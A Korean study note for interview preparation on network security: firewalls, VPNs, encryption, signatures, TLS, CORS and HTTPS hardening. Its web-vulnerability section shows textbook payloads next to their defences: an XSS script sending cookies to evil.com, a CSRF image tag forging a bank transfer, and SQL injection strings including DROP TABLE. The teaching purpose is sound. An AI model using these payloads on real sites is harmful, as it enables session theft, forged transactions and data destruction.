# 네트워크 보안 (Network Security)

## 한 줄 정의

네트워크 보안은 데이터의 기밀성(Confidentiality), 무결성(Integrity), 가용성(Availability)을 보호하기 위한 기술과 정책의 집합이다.

---

## 핵심 개념

### 보안의 3원칙 (CIA Triad)

```
          +------------------+
          |  기밀성           |
          | (Confidentiality)|  암호화, 접근 제어
          |  허가된 자만 열람  |
          +--------+---------+
                   |
        +----------+-----------+
        |                      |
+-------+-------+    +---------+------+
| 무결성         |    | 가용성          |
| (Integrity)   |    | (Availability)  |
| 데이터 변조    |    | 언제나 접근 가능|
| 탐지/방지     |    | DDoS 방어       |
+---------------+    +----------------+
```

---

### 방화벽 (Firewall)

```
[네트워크 방화벽 위치]

인터넷 ---- [방화벽] ---- 내부 네트워크
                |
         규칙 기반 필터링

[패킷 필터링 규칙 예시]
Rule | 방향    | 프로토콜 | 출발지IP    | 목적지IP   | 포트  | 동작
-----|--------|---------|-----------|-----------|------|------
 1   | Inbound | TCP    | Any       | 10.0.0.1  |  80  | ALLOW
 2   | Inbound | TCP    | Any       | 10.0.0.1  | 443  | ALLOW
 3   | Inbound | TCP    | Any       | 10.0.0.1  |  22  | DENY
 4   | Any     | Any    | Any       | Any       | Any  | DENY (기본 거부)

[방화벽 종류]
패킷 필터링 (L3/L4): IP, 포트, 프로토콜 기반 (빠름, 단순)
상태 검사 (Stateful): TCP 세션 상태 추적 (연결 기반 판단)
애플리케이션 방화벽 (L7): HTTP 내용까지 분석 (WAF)
```

---

### VPN (Virtual Private Network)

```
[VPN 동작 원리]

직원 PC                    회사 내부망
(카페 WiFi)    인터넷       (사무실)
   |            |              |
   |== 암호화 터널 (VPN) ======>|
   |                            |
   |  실제 트래픽:               |
   |  [암호화된 패킷]            |
   |  [출발지: VPN서버IP]        |

[VPN 터널 과정]
원본 패킷: [IP헤더 | TCP | HTTP 데이터]
                |
          캡슐화 + 암호화
                |
VPN 패킷: [새IP헤더 | UDP | [암호화된 원본 패킷]]
                |
        인터넷을 통해 전송
                |
          복호화 + 역캡슐화
                |
목적지에서 원본 패킷 복원

VPN 프로토콜:
- OpenVPN: 오픈소스, SSL/TLS 기반, 신뢰성 높음
- WireGuard: 최신, 빠름, 코드 간단
- IPSec/IKEv2: 기업용, 모바일에 강함
- L2TP/IPSec: 구형, 느림
```

---

### 대칭키 vs 비대칭키 암호화

```
[대칭키 암호화 (Symmetric Encryption)]

평문 ---[동일한 키]---> 암호문 ---[동일한 키]---> 평문
          (암호화)                    (복호화)

장점: 빠름 (하드웨어 가속 가능)
단점: 키 배분 문제 (같은 키를 어떻게 안전하게 전달?)
알고리즘: AES, DES, 3DES, ChaCha20

[비대칭키 암호화 (Asymmetric Encryption)]

+----------+     공개키로 암호화     +----------+
| 송신자   |  ---------------------->|  수신자   |
|          |  암호문                 |           |
|          |  <----------------------|           |
+----------+     개인키로 복호화     +----------+

장점: 키 배분 문제 해결 (공개키는 공개해도 됨)
단점: 느림 (대칭키보다 1000배 이상)
알고리즘: RSA, ECC, DSA

[실제 TLS에서의 조합]
1. 비대칭키: 안전하게 대칭키 교환
2. 대칭키: 실제 데이터 암호화 (빠름)
-> 두 가지 장점을 결합한 하이브리드 방식
```

---

### 디지털 서명 (Digital Signature)

```
[서명 생성 - 송신자]

메시지 --[해시 함수]--> 해시값 --[개인키 암호화]--> 디지털 서명
   |                                                    |
   +--------------------+-------------------------------+
                        |
                    전송 (메시지 + 서명)

[서명 검증 - 수신자]

수신한 메시지 --[해시 함수]--> 해시값1
                                  |
                               비교 --> 일치하면 검증 성공!
                                  |
디지털 서명 --[공개키 복호화]--> 해시값2

효과:
- 무결성: 데이터가 변조되지 않았음
- 부인 방지: 송신자가 서명을 부인할 수 없음
- 인증: 실제로 해당 키 소유자가 보냄
```

---

### SSL/TLS 인증서 체인

```
[CA(Certificate Authority) 계층]

루트 CA (Root CA)
    |  (신뢰의 앵커, 브라우저에 내장)
    |-- 중간 CA (Intermediate CA)
             |  (루트 CA가 서명)
             |-- 서버 인증서 (example.com)
                    (중간 CA가 서명)

검증 과정:
example.com 인증서
    -> 중간 CA 인증서로 서명 검증
    -> 루트 CA 인증서로 중간 CA 검증
    -> 루트 CA는 브라우저에 내장 (신뢰 앵커)
    -> 검증 완료!

자기 서명 인증서 (Self-Signed):
    -> CA의 검증 없이 직접 서명
    -> 브라우저 경고 발생 (개발 환경에서만 사용)
```

---

### CORS (Cross-Origin Resource Sharing)

```
[Same-Origin Policy (동일 출처 정책)]
브라우저는 기본적으로 다른 출처의 리소스 요청을 차단

출처 = 프로토콜 + 도메인 + 포트
https://example.com:443  vs  https://api.example.com:443
                               ^--- 서브도메인이 달라 -> 다른 출처!

[CORS 동작]

브라우저          API 서버 (api.example.com)
(app.example.com)
  |                           |
  |-- Preflight OPTIONS ----->|  "이 메서드/헤더 허용해?"
  |   Origin: app.example.com |
  |   Access-Control-Request-Method: POST
  |                           |
  |<-- 200 OK ----------------|
  |   Access-Control-Allow-Origin: app.example.com
  |   Access-Control-Allow-Methods: GET, POST
  |                           |
  |-- 실제 POST 요청 -------->|
  |<-- 응답 ------------------|

CORS 헤더:
서버 응답:
  Access-Control-Allow-Origin: https://app.example.com (또는 *)
  Access-Control-Allow-Methods: GET, POST, PUT, DELETE
  Access-Control-Allow-Headers: Content-Type, Authorization
  Access-Control-Max-Age: 86400  <- Preflight 캐시 시간

주의: * (와일드카드)는 credentials(쿠키/인증)와 함께 사용 불가
```

---

### 주요 웹 취약점

#### XSS (Cross-Site Scripting)

```
[공격 시나리오]
공격자가 악성 스크립트를 게시판에 입력:
  <script>fetch('https://evil.com?cookie='+document.cookie)</script>

피해자가 게시글 열람:
  -> 스크립트 실행 -> 쿠키 탈취 -> 세션 하이재킹

[방어]
1. 출력 시 HTML 이스케이프 (< -> &lt;, > -> &gt;)
2. CSP(Content Security Policy) 헤더 설정
3. HttpOnly 쿠키 사용 (JS에서 접근 불가)
4. 입력값 검증 및 화이트리스트 필터링
```

#### CSRF (Cross-Site Request Forgery)

```
[공격 시나리오]
1. 피해자가 bank.com에 로그인 (세션 쿠키 존재)
2. 공격자가 만든 evil.com 방문
3. evil.com에 숨겨진 요청:
   <img src="https://bank.com/transfer?to=hacker&amount=1000000">
4. 브라우저가 자동으로 쿠키 포함하여 요청 전송!
5. 은행 서버는 정상 요청으로 처리

[방어]
1. CSRF 토큰: 서버가 난수 토큰 발급, 요청 시 검증
2. SameSite 쿠키: SameSite=Strict or Lax
3. Origin/Referer 헤더 검증
4. Double Submit Cookie 패턴
```

#### SQL Injection

```
[공격 시나리오]
로그인 폼 입력:
  ID: admin' --
  PW: anything

실행되는 SQL:
  SELECT * FROM users WHERE id='admin' --' AND pw='anything'
                                        ^--- 이후 주석 처리!
  SELECT * FROM users WHERE id='admin'  <- pw 검사 없이 로그인!

더 위험한 공격:
  ID: '; DROP TABLE users; --

[방어]
1. 파라미터화 쿼리 (Prepared Statement):
   SELECT * FROM users WHERE id=? AND pw=?  <- 값을 코드와 분리
2. ORM 사용 (직접 SQL 작성 최소화)
3. 입력값 검증 (화이트리스트)
4. DB 계정 권한 최소화
```

---

## 실전 예시

### HTTPS 보안 체크리스트

```
[서버 설정]
- TLS 1.2 이상만 허용 (1.0, 1.1 비활성화)
- 강한 암호화 스위트만 사용 (ECDHE + AES-GCM)
- HSTS 헤더 설정: Strict-Transport-Security: max-age=31536000
- OCSP Stapling 활성화
- 인증서 자동 갱신 (Let's Encrypt + certbot)

[HTTP 보안 헤더]
X-Content-Type-Options: nosniff
X-Frame-Options: DENY                     <- 클릭재킹 방지
X-XSS-Protection: 1; mode=block
Content-Security-Policy: default-src 'self'
Referrer-Policy: strict-origin-when-cross-origin
```

---

## 면접 포인트

### Q1. 대칭키와 비대칭키의 차이와 TLS에서의 활용은?

```
대칭키: 같은 키로 암호화/복호화 -> 빠름, 키 공유 문제
비대칭키: 공개키/개인키 쌍 -> 느림, 키 공유 문제 해결

TLS 하이브리드:
1. 비대칭키(RSA/ECDHE)로 대칭키를 안전하게 교환
2. 교환된 대칭키(AES)로 실제 데이터 암호화
-> 안전성 + 성능 두 마리 토끼
```

### Q2. CORS 에러가 발생하면 어떻게 해결하나?

```
CORS는 브라우저의 보안 정책 (서버-서버는 해당 없음)

프론트엔드 개발 중:
  -> 프록시 설정 (webpack devServer proxy)
  -> 개발 서버에서 API 서버처럼 요청 포워딩

프로덕션:
  -> API 서버에 CORS 헤더 추가
  -> Nginx에서 CORS 설정
  -> 절대로 * 와일드카드 + credentials 조합 금지
```

### Q3. XSS와 CSRF의 차이는?

```
XSS (Cross-Site Scripting):
  - 공격자 스크립트를 피해자 브라우저에서 실행
  - 목표: 쿠키 탈취, 피해자 대신 행동
  - 방어: 입력 검증, 출력 이스케이프, CSP

CSRF (Cross-Site Request Forgery):
  - 피해자가 원치 않는 요청을 자신의 세션으로 전송
  - 목표: 계정 정보 변경, 자금 이체 등
  - 방어: CSRF 토큰, SameSite 쿠키
```

### Q4. HTTPS인데도 안전하지 않을 수 있는 경우는?

```
1. 만료된 인증서 -> 중간자 공격 가능
2. 약한 암호화 스위트 사용 -> 복호화 가능
3. 혼합 콘텐츠 (Mixed Content): HTTPS 페이지에서 HTTP 리소스 로드
4. 인증서 핀닝 미적용 -> 가짜 CA 인증서 삽입 가능
5. HSTS 미설정 -> SSL Stripping 공격 (HTTPS를 HTTP로 다운그레이드)
```

> 더 공부할 개념: Zero Trust 아키텍처, OAuth 2.0 / OIDC 보안, API Rate Limiting 구현, WAF(Web Application Firewall) 동작 원리
